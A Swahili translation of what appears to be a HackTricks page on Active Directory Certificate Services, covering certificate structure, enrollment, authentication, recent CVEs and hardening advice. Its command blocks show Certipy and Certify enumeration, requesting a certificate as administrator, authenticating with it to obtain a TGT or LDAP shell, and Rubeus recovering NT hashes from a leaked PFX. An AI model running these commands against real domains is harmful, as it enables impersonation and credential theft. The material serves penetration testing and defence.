# <span class="translation-source-anchor" id="ad-certificates"></span>Vyeti vya AD

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Utangulizi

### <span class="translation-source-anchor" id="components-of-a-certificate"></span>Vipengele vya Cheti

- **Subject** ya cheti hutambulisha mmiliki wake.
- **Ufunguo wa Umma** huambatana na ufunguo unaomilikiwa kwa faragha ili kuunganisha cheti na mmiliki wake halali.
- **Kipindi cha Uhalali**, kinachobainishwa na tarehe za **NotBefore** na **NotAfter** , huonyesha muda ambao cheti kinatumika.
- **Nambari ya Utambulisho** ya kipekee, inayotolewa na Mamlaka ya Vyeti (CA), hutambulisha kila cheti.
- **Mtoaji** humaanisha CA iliyotoa cheti.
- **SubjectAlternativeName** huruhusu kuongeza majina ya ziada kwa subject, na hivyo kuongeza unyumbufu wa utambulisho.
- **Vizuizi vya Msingi** hubainisha iwapo cheti ni cha CA au cha huluki ya mwisho, na hufafanua vizuizi vya matumizi.
- **Matumizi Yaliyopanuliwa ya Ufunguo (EKUs)** hufafanua madhumuni mahususi ya cheti, kama vile kusaini msimbo au kusimba barua pepe, kupitia Vitambulishi vya Vitu (OIDs).
- **Algoriti ya Sahihi** hubainisha mbinu ya kusaini cheti.
- **Sahihi**, inayoundwa kwa ufunguo wa faragha wa mtoaji, huhakikisha uhalisi wa cheti.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="special-considerations"></span>Mambo Maalum ya Kuzingatia

- **Majina Mbadala ya Subject (SANs)** hupanua matumizi ya cheti kwa vitambulisho vingi, jambo muhimu kwa seva zenye vikoa vingi. Michakato salama ya utoaji ni muhimu ili kuepuka hatari ya washambuliaji kujifanya wengine kwa kuchezea vipimo vya SAN.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-authorities-cas-in-active-directory-ad"></span>Mamlaka za Vyeti (CAs) katika Active Directory (AD)

AD CS hutambua vyeti vya CA katika msitu wa AD kupitia kontena maalum, kila moja likiwa na jukumu lake la kipekee:<sup>[[4]](#references)</sup>

- Kontena la **Mamlaka za Uthibitishaji** huhifadhi vyeti vya CA za msingi zinazoaminika.
- Kontena la **Huduma za Uandikishaji** linaeleza CAs za Enterprise na violezo vyake vya vyeti.
- Kitu cha **NTAuthCertificates** kinajumuisha vyeti vya CA vilivyoidhinishwa kwa uthibitishaji wa AD.
- Kontena la **AIA (Ufikiaji wa Taarifa za Mamlaka)** huwezesha uthibitishaji wa mnyororo wa vyeti kwa kutumia vyeti vya CA vya kati na vya kuvuka.

### <span class="translation-source-anchor" id="certificate-acquisition-client-certificate-request-flow"></span>Upatikanaji wa Cheti: Mchakato wa Ombi la Cheti cha Mteja

1. Mchakato wa ombi huanza kwa wateja kutafuta CA ya Enterprise.
2. CSR huundwa ikiwa na ufunguo wa umma na maelezo mengine, baada ya kutengeneza jozi ya funguo za umma na za faragha.
3. CA hutathmini CSR dhidi ya violezo vya cheti vinavyopatikana, kisha hutoa cheti kulingana na ruhusa za kiolezo.
4. Baada ya kuidhinishwa, CA hutia saini cheti kwa kutumia ufunguo wake wa faragha na kukirejesha kwa mteja.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-templates"></span>Violezo vya Cheti

Violezo hivi, vinavyofafanuliwa ndani ya AD, huainisha mipangilio na ruhusa za kutoa vyeti, ikijumuisha EKU zinazoruhusiwa na haki za kujiandikisha au kufanya marekebisho, ambazo ni muhimu katika kudhibiti ufikiaji wa huduma za vyeti.<sup>[[4]](#references)</sup>

**Toleo la skima ya kiolezo ni muhimu.** Violezo vya zamani vya **v1** (kwa mfano, kiolezo kilichojengewa ndani cha **WebServer** ) havina vidhibiti kadhaa vya kisasa vya utekelezaji. Utafiti wa **ESC15/EKUwu** ulionyesha kuwa kwenye **violezo vya v1**, mwombaji anaweza kupachika **sera za programu/EKU** ndani ya CSR ambazo **hupewa kipaumbele kuliko** EKU zilizosanidiwa kwenye kiolezo, na hivyo kuwezesha vyeti vya uthibitishaji wa mteja, wakala wa uandikishaji, au kutia saini msimbo, zikiwa na haki za kujiandikisha pekee. Pendelea **violezo vya v2/v3**, ondoa au badilisha violezo-msingi vya v1, na weka EKU zenye upeo finyu unaolingana na madhumuni yaliyokusudiwa.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="certificate-enrollment"></span>Uandikishaji wa Cheti

Mchakato wa kuandikisha vyeti huanzishwa na msimamizi ambaye **huunda kiolezo cha cheti**, kisha **huchapishwa** na Mamlaka ya Vyeti ya Biashara (CA). Hii hufanya kiolezo kipatikane kwa wateja kujiandikisha, hatua inayotekelezwa kwa kuongeza jina la kiolezo kwenye sehemu ya `certificatetemplates` ya kitu cha Active Directory.<sup>[[4]](#references)</sup>

Ili mteja aweze kuomba cheti, ni lazima apewe **haki za kujiandikisha** . Haki hizi hufafanuliwa na vifafanuzi vya usalama kwenye kiolezo cha cheti na kwenye CA ya Biashara yenyewe. Ili ombi lifanikiwe, ruhusa lazima zitolewe katika maeneo yote mawili.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="template-enrollment-rights"></span>Haki za Kujiandikisha za Kiolezo

Haki hizi hubainishwa kupitia Maingizo ya Udhibiti wa Ufikiaji (ACE), yanayofafanua ruhusa kama vile:<sup>[[4]](#references)</sup>

- **Certificate-Enrollment** na **Certificate-AutoEnrollment** , kila moja likihusishwa na GUID mahususi.
- **ExtendedRights**, zinazoruhusu ruhusa zote zilizopanuliwa.
- **FullControl/GenericAll**, zinazotoa udhibiti kamili wa kiolezo.

### <span class="translation-source-anchor" id="enterprise-ca-enrollment-rights"></span>Haki za Kujiandikisha za CA ya Biashara

Haki za CA zimeainishwa katika kifafanuzi chake cha usalama, kinachoweza kufikiwa kupitia dashibodi ya usimamizi wa Mamlaka ya Vyeti. Baadhi ya mipangilio huruhusu hata watumiaji wenye mapendeleo ya chini kufikia mfumo kwa mbali, jambo ambalo linaweza kuleta hatari ya kiusalama.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="additional-issuance-controls"></span>Vidhibiti vya Ziada vya Utoaji

Vidhibiti fulani vinaweza kutumika, kama vile:<sup>[[4]](#references)</sup>

- **Idhini ya Msimamizi**: Huacha maombi katika hali ya kusubiri hadi msimamizi wa vyeti ayaidhinishe.
- **Mawakala wa Uandikishaji na Saini Zilizoidhinishwa**: Hubainisha idadi ya saini zinazohitajika kwenye CSR na OID za Sera ya Programu zinazohitajika.

### <span class="translation-source-anchor" id="methods-to-request-certificates"></span>Mbinu za Kuomba Vyeti

Vyeti vinaweza kuombwa kupitia:<sup>[[4]](#references)</sup>

1. **Itifaki ya Usajili wa Vyeti ya Mteja wa Windows** (MS-WCCE), kwa kutumia violesura vya DCOM.
2. **Itifaki ya Mbali ya ICertPassage** (MS-ICPR), kupitia mabomba yenye majina au TCP/IP.
3. **Kiolesura cha wavuti cha usajili wa vyeti**, huku jukumu la Usajili wa Vyeti kupitia Wavuti la Mamlaka ya Vyeti likiwa limesakinishwa.
4. **Huduma ya Usajili wa Vyeti** (CES), kwa kushirikiana na huduma ya Sera ya Usajili wa Vyeti (CEP).
5. **Huduma ya Usajili wa Vifaa vya Mtandao** (NDES) kwa vifaa vya mtandao, kwa kutumia Itifaki Rahisi ya Usajili wa Vyeti (SCEP).

Watumiaji wa Windows wanaweza pia kuomba vyeti kupitia GUI (`certmgr.msc` au `certlm.msc`) au zana za mstari wa amri (`certreq.exe` au amri ya `Get-Certificate` ya PowerShell).

```bash
# Example of requesting a certificate using PowerShell
Get-Certificate -Template "User" -CertStoreLocation "cert:\\CurrentUser\\My"
```

## <span class="translation-source-anchor" id="certificate-authentication"></span>Uthibitishaji kwa Vyeti

Active Directory (AD) hutumia uthibitishaji kwa vyeti, hasa kwa kutumia itifaki za **Kerberos** na **Secure Channel (Schannel)** .<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="kerberos-authentication-process"></span>Mchakato wa Uthibitishaji wa Kerberos

Katika mchakato wa uthibitishaji wa Kerberos, ombi la mtumiaji la Tiketi ya Kutoa Tiketi (TGT) husainiwa kwa kutumia **ufunguo wa faragha** wa cheti cha mtumiaji. Ombi hili hukaguliwa mara kadhaa na kidhibiti cha kikoa, ikiwemo **uhalali**, **mnyororo wa uthibitishaji**, na **hali ya kubatilishwa** kwa cheti. Ukaguzi pia unajumuisha kuthibitisha kuwa cheti kimetoka kwenye chanzo kinachoaminika na kuthibitisha kuwa mtoaji wake yumo katika **hifadhi ya vyeti ya NTAUTH**. Ukaguzi ukifaulu, TGT hutolewa. Kipengee cha **`NTAuthCertificates`** katika AD, kinachopatikana katika:

```bash
CN=NTAuthCertificates,CN=Public Key Services,CN=Services,CN=Configuration,DC=<domain>,DC=<com>
```

ni muhimu katika kuweka msingi wa uaminifu kwa uthibitishaji wa vyeti.<sup>[[4]](#references)</sup>

Tangu kutolewa kwa **KB5014754** , uthibitishaji wa kisasa wa vyeti vya Kerberos unahusu zaidi **nguvu ya ulinganishaji**, si EKU pekee.<sup>[[2]](#references)</sup> Katika misitu iliyoimarishwa kiusalama:

- Cheti chenye **UPN/DNS SAN** pekee huenda kisitoshe tena kuingia.
- KDC hupendelea **ufungamanisho thabiti**, kwa kawaida **kiendelezi cha usalama cha SID** (`1.3.6.1.4.1.311.25.2`) au ulinganishaji thabiti uliowekwa wazi katika `altSecurityIdentities`.
- Cheti kikikosa ulinganishaji thabiti, DC huweka kumbukumbu ya **Kitambulisho cha Tukio 39/41 cha Kdcsvc** katika hali ya ulinganifu na hukataa uthibitishaji katika hali ya utekelezaji.
- Katika njia za mashambulizi mseto, **ESC9/ESC16** ni muhimu kwa sababu huondoa kiendelezi cha SID kwenye vyeti vinavyotolewa; kisha waendeshaji hutegemea ulinganishaji uliowekwa wazi au miundo ya SID ya URL ya SAN pale njia ya shambulizi inapoiruhusu.

### <span class="translation-source-anchor" id="secure-channel-schannel-authentication"></span>Uthibitishaji wa Secure Channel (Schannel)

Schannel huwezesha miunganisho salama ya TLS/SSL, ambapo wakati wa mazungumzo ya kuanzisha muunganisho, mteja huwasilisha cheti ambacho, kikithibitishwa kwa mafanikio, huwezesha ufikiaji.<sup>[[5]](#references)</sup> Ulinganishaji wa cheti na akaunti ya AD unaweza kuhusisha utendaji wa Kerberos wa **S4U2Self** au **Jina Mbadala la Mada (SAN)** la cheti, miongoni mwa mbinu nyingine.<sup>[[4]](#references)</sup>

Schannel pia ni njia mbadala inayotumika iwapo **PKINIT** haipatikani. Kwa mfano, ikiwa kidhibiti cha kikoa hakina cheti kinachofaa cha **Kuingia kwa Kadi Mahiri** , zana za `certipy auth`/PKINIT zinaweza kushindwa kupata TGT, lakini cheti hicho hicho bado kinaweza kutumika kwa **LDAPS** au **LDAP StartTLS** kwa uthibitishaji na shughuli za LDAP.

### <span class="translation-source-anchor" id="ad-certificate-services-enumeration"></span>Uhesabuji wa Huduma za Vyeti za AD

Huduma za vyeti za AD zinaweza kuhesabiwa kupitia maswali ya LDAP, na kufichua taarifa kuhusu **Mamlaka za Vyeti za Biashara (CA)** na usanidi wake. Hii inaweza kufikiwa na mtumiaji yeyote aliyeingia kwenye kikoa bila ruhusa maalum.<sup>[[4]](#references)</sup> Zana kama **[Certify](https://github.com/GhostPack/Certify)** na **[Certipy](https://github.com/ly4k/Certipy)** hutumika kwa uhesabuji na tathmini ya udhaifu katika mazingira ya AD CS.<sup>[[6]](#references)</sup>

Amri za kutumia zana hizi ni pamoja na:

```bash
# Enumerate trusted root CA certificates, Enterprise CAs, and web endpoints
Certify.exe cas

# Identify vulnerable templates and dump relevant permissions
Certify.exe find /vulnerable
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /showAdmins

# Certipy 5.x enumeration focused on enabled/vulnerable templates
certipy find -enabled -vulnerable -hide-admins -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Save JSON/CSV output for offline review or BloodHound correlation
certipy find -json -output corp_adcs -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Request a certificate over the Web Enrollment endpoint or DCOM/RPC
certipy req -web -ca corp-CA -target ca.corp.local -template WebServer -upn john@corp.local -dns www.corp.local
certipy req -ca corp-CA -target ca.corp.local -template User -upn administrator@corp.local -sid S-1-5-21-...-500

# Use the issued certificate either for PKINIT or directly for LDAP Schannel auth
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10 -ldap-shell

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

### <span class="translation-source-anchor" id="certify-enumeration-flags-and-pkinit-with-rubeus"></span>Chaguo za uhesabuji za Certify na PKINIT kwa kutumia Rubeus

Miundo ifuatayo ya amri za Certify huhifadhi vichujio na chaguo zake tofauti za matokeo.<sup>[[6]](#references)</sup>

```bash
# Enumerate trusted root CA certificates, Enterprise CAs and HTTP enrollment endpoints
# Useful flags: /domain, /path, /hideAdmins, /showAllPermissions, /skipWebServiceChecks
Certify.exe cas [/ca:SERVER\ca-name | /domain:domain.local | /path:CN=Configuration,DC=domain,DC=local] [/hideAdmins] [/showAllPermissions] [/skipWebServiceChecks]

# Identify vulnerable certificate templates and filter for common abuse cases
Certify.exe find
Certify.exe find /vulnerable [/currentuser]
Certify.exe find /enrolleeSuppliesSubject   # ESC1 candidates (CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT)
Certify.exe find /clientauth                # templates with client-auth EKU
Certify.exe find /showAllPermissions        # include template ACLs in output
Certify.exe find /json /outfile:C:\Temp\adcs.json

# Enumerate PKI object ACLs (Enterprise PKI container, templates, OIDs) – useful for ESC4/ESC7 discovery
Certify.exe pkiobjects [/domain:domain.local] [/showAdmins]

# Use Certipy for enumeration and identifying vulnerable templates
certipy find -vulnerable -u john@corp.local -p Passw0rd -dc-ip 172.16.126.128

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

Rubeus pia inaweza kutumia cheti cha PFX kinacholindwa na nenosiri kwa uthibitishaji wa PKINIT na kuomba TGT. Swichi ya hiari ya `/getcredentials` huomba tiketi ya huduma ya U2U na kujaribu kurejesha heshi ya NT ya akaunti:<sup>[[7]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:<USER> /certificate:C:\temp\leaked.pfx /password:<PFX_PASSWORD> /getcredentials /ptt
```

Kwa matumizi mabaya ya violezo na CA mahususi kwa ESC, angalia [Upandishaji wa Haki za Kikoa kupitia AD CS](ad-certificates/domain-escalation.md).

---

## <span class="translation-source-anchor" id="recent-vulnerabilities--security-updates-2022-2025"></span>Udhaifu wa Hivi Karibuni na Masasisho ya Usalama (2022-2025)

| Mwaka | Kitambulisho / Jina | Athari | Mambo Muhimu ya Kukumbuka |
|------|-----------|--------|----------------|
| 2022 | **CVE-2022-26923** – “Cheti kilichokaangwa” / ESC6 | *Upandishaji wa haki* kwa kughushi vyeti vya akaunti za mashine wakati wa PKINIT. | Kiraka kimejumuishwa katika masasisho ya usalama ya **Mei 10, 2022** . Vidhibiti vya ukaguzi na ulinganishaji thabiti vilianzishwa kupitia **KB5014754**; mazingira sasa yanapaswa kuwa katika hali ya *Utekelezaji Kamili* .  |
| 2023 | **CVE-2023-35350 / 35351** | *Utekelezaji wa msimbo kwa mbali* katika majukumu ya AD CS Web Enrollment (certsrv) na CES. | PoC za umma ni chache, lakini vipengele vya IIS vilivyo hatarini mara nyingi vimefichuliwa ndani ya mtandao. Kiraka kilitolewa katika Jumanne ya Masasisho ya **Julai 2023** .  |
| 2024 | **CVE-2024-49019** – “EKUwu” / ESC15 | Kwenye **violezo vya v1**, mwombaji aliye na haki za kujisajili anaweza kupachika **Application Policies/EKU** kwenye CSR, ambazo hupendelewa kuliko EKU za kiolezo, na hivyo kutoa vyeti vya uthibitishaji wa mteja, wakala wa usajili au utiaji saini wa msimbo. | Kimeshashughulikiwa na kiraka cha **Novemba 12, 2024**. Badilisha au weka violezo vya v1 vilivyo bora zaidi (kwa mfano, WebServer chaguomsingi), zuia EKU kulingana na madhumuni na punguza haki za kujisajili. |

### <span class="translation-source-anchor" id="microsoft-hardening-timeline-kb5014754"></span>Ratiba ya Microsoft ya kuimarisha usalama (KB5014754)

Microsoft ilianzisha utekelezaji wa awamu tatu (Uoanifu → Ukaguzi → Utekelezaji) ili kuhamisha uthibitishaji wa cheti cha Kerberos kutoka kwenye ramani dhaifu zisizo wazi. Kuanzia **Februari 11, 2025**, vidhibiti vya kikoa hubadilika kiotomatiki kwenda kwenye **Utekelezaji Kamili** ikiwa thamani ya usajili ya `StrongCertificateBindingEnforcement` haijawekwa. Microsoft baadaye ilisasisha ratiba ili kuruhusu kurejea kwenye hali ya uoanifu hadi sasisho la usalama la **Septemba 9, 2025** .<sup>[[2]](#references)</sup> Wasimamizi wanapaswa:

1. Sakinisha viraka kwenye DC zote na seva za AD CS (Mei 2022 au toleo la baadaye).
2. Fuatilia ID za Tukio 39/41 kwa ramani dhaifu katika awamu ya *Ukaguzi* .
3. Toa upya vyeti vya uthibitishaji wa mteja kwa kutumia **kiendelezi cha SID** kipya au usanidi ramani madhubuti za mwongozo kabla utekelezaji haujazizuia ramani dhaifu.

### <span class="translation-source-anchor" id="operator-notes-for-hardened-forests"></span>Dokezo kwa waendeshaji kuhusu misitu iliyoimarishwa usalama

- **ESC1/ESC6 peke yake si simulizi nzima tena** katika mazingira ya 2025 na kuendelea. Ukiomba cheti kwa niaba ya huluki nyingine, kwa kawaida unahitaji pia ushahidi wa ulinganishaji thabiti, kama vile kiendelezi cha SID au ulinganishaji uliobainishwa wazi.
- **ESC15 (EKUwu)** ni muhimu zaidi katika mazingira ambayo hayajapakiwa viraka, kwa kuwa hubadilisha violezo visivyo hatari vya **v1** , kama vile **WebServer** , kuwa vyeti vyenye uwezo wa uthibitishaji au wakala wa usajili kwa kuingiza **Sera za Programu**. Kerberos PKINIT bado hutathmini EKU, lakini **LDAP Schannel** pia huzingatia Sera za Programu, hivyo matumizi mabaya yanayotegemea LDAP bado yanawezekana.<sup>[[1]](#references)</sup>
- **ESC16** ni mpangilio unaohusu CA nzima: CA ikizima kiendelezi cha usalama cha SID kote, kila cheti kinachotolewa hurudi kwenye tabia dhaifu zaidi ya ulinganishaji, isipokuwa msururu wa shambulio uweke SID kwa kutumia umbizo jingine linaloungwa mkono.
- **Ruhusa za ESC7 ni tofauti:** ruhusa ya CA ya `ManageCA` inaweza kuruhusu mabadiliko ya mipangilio kama vile `EDITF_ATTRIBUTESUBJECTALTNAME2` (ESC6), ilhali `ManageCertificates` hudhibiti uidhinishaji wa maombi. Kipengee cha Deny kilichowekwa wazi kwenye ruhusa za msimamizi wa vyeti kinaweza kuzuia njia hiyo ya uidhinishaji hata kama Allow pia ipo; tathmini ACL inayotumika ya CA kabla ya kuunganisha mipangilio na violezo. Tazama [tathmini ya Microsoft ya ACL za CA](https://learn.microsoft.com/en-us/defender-for-identity/security-assessment-edit-vulnerable-ca-setting).

---

## <span class="translation-source-anchor" id="detection--hardening-enhancements"></span>Maboresho ya Ugunduzi na Uimarishaji wa Usalama

* **Kihisi cha AD CS cha Defender for Identity (2023-2024)** sasa huonyesha tathmini za hali ya usalama za ESC1-ESC8/ESC11 na kutoa arifa za wakati halisi, kama vile *“Kutolewa kwa cheti cha kidhibiti cha kikoa kwa kifaa kisicho kidhibiti cha kikoa”* (ESC8) na *“Zuia Usajili wa Cheti kwa kutumia Sera za Programu zisizowekewa vikwazo”* (ESC15). Hakikisha vihisi vimesakinishwa kwenye seva zote za AD CS ili kufaidika na ugunduzi huu.<sup>[[3]](#references)</sup>
* Zima au weka mipaka mikali kwenye chaguo la **“Wasilisha katika ombi”** kwenye violezo vyote; pendelea thamani za SAN/EKU zilizobainishwa wazi.
* Ondoa **Any Purpose** au **No EKU** kwenye violezo isipokuwa ikiwa ni lazima kabisa (hushughulikia hali za ESC2).
* Hitaji **idhini ya msimamizi** au taratibu maalum za Wakala wa Usajili kwa violezo nyeti (kwa mfano, WebServer / CodeSigning).
* Weka vizuizi kwa usajili wa wavuti (`certsrv`) na miisho ya CES/NDES kwa kuiruhusu kwenye mitandao inayoaminika pekee au kuilinda kwa uthibitishaji wa cheti cha mteja.
* Lazimisha usimbaji fiche wa usajili wa RPC (`certutil -setreg CA\InterfaceFlags +IF_ENFORCEENCRYPTICERTREQUEST`) ili kupunguza ESC11 (relay ya RPC). Bendera hii **imewashwa kwa chaguomsingi**, lakini mara nyingi huzimwa kwa wateja wa zamani, na hivyo kufungua tena hatari ya relay.
* Linda **miisho ya usajili inayotumia IIS** (CES/Certsrv) (IIS): zima NTLM inapowezekana au hitaji HTTPS + Extended Protection ili kuzuia mashambulizi ya relay ya ESC8.

Tathmini ESC11 kwenye seva inayoendesha CA, ambayo inaweza kuwa seva mwanachama wa kikoa badala ya kidhibiti kikoa. Soma `InterfaceFlags` ya CA inayotumika chini ya `HKLM\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration`; thamani isiyoweza kusomeka au ambayo haipo inaashiria matokeo yasiyojulikana, si uthibitisho kwamba usimbaji fiche wa RPC umezimwa. Biti ya `IF_ENFORCEENCRYPTICERTREQUEST` iliyo wazi ni kidokezo cha usanidi ambacho bado kinahitaji mwisho wa RPC wa usajili unaoweza kufikiwa, kitambulisho kinachoweza kulazimishwa kutumika, na kiolezo cha cheti kinachoweza kutumika. Kwa ESC8, changamoto ya HTTP NTLM pekee haitoshi: thibitisha kwamba kuna mwisho wa usajili unaofanya kazi.

---

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [EKUwu: Sio ESC nyingine tu ya AD CS](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [2] [KB5014754: Mabadiliko ya uthibitishaji unaotegemea vyeti kwenye vidhibiti vya kikoa vya Windows](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [3] [Tathmini za hali ya usalama wa vyeti - Microsoft Defender for Identity](https://learn.microsoft.com/en-us/defender-for-identity/security-posture-assessments/certificates)
- [4] [Certified Pre-Owned: Kutumia vibaya Huduma za Cheti za Active Directory](https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf)
- [5] [Uthibitishaji wa Mteja wa SSL/TLS ni Nini na Hufanyaje Kazi?](https://comodosslstore.com/blog/what-is-ssl-tls-client-authentication-how-does-it-work.html)
- [6] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [7] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)

{{#include ../../banners/hacktricks-training.md}}
